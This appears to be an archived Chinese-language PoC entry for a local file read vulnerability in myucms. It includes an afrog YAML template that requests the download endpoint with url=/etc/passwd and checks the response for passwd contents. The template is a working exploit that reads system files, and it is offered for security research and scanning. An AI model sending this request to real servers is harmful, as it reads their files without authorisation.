---
title: 'myucms-lfr: myucms lfr'
cve: ''
severity: 高危
type: ''
vendor: ''
product: myucms
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/myucms-lfr.yaml
biupoc_url: https://poc.biu.life/ti/k39dMoO8RcGL-19RqifgMbvesIY-ghEx_jkdIbY0dUHOd6DRFiFmMo8
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/myucms-lfr.yaml
- https://github.com/chaitin/xray-plugins/blob/main/poc/manual/myucms-lfr.yml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.2.2
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://github.com/Elsfa7-110/kenzer-templates
- https://app.opencve.io/cve/?vendor=myucms_project
---

# myucms-lfr: myucms lfr

> 数据来源：[BiuPoC](https://poc.biu.life/ti/k39dMoO8RcGL-19RqifgMbvesIY-ghEx_jkdIbY0dUHOd6DRFiFmMo8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：myucms
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

myucms 存在本地文件读取漏洞，攻击者通过漏洞可以读取服务器任意文件

## PoC

```yaml
id: myucms-lfr

info:
  name: myucms lfr
  author: jinqi
  severity: high
  description: |-
    myucms 存在本地文件读取漏洞，攻击者通过漏洞可以读取服务器任意文件
  tags: myucms,lfr
  created: 2025/03/27

rules:
  r0:
    request:
      method: GET
      path: /index.php/bbs/index/download?url=/etc/passwd&name=1.txt&local=1
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_myucms-lfr-myucms-lfr.yaml`](../../pocs/2025/2025_myucms-lfr-myucms-lfr.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/myucms-lfr.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/myucms-lfr.yaml
- https://github.com/chaitin/xray-plugins/blob/main/poc/manual/myucms-lfr.yml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.2.2
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://github.com/Elsfa7-110/kenzer-templates
- https://app.opencve.io/cve/?vendor=myucms_project
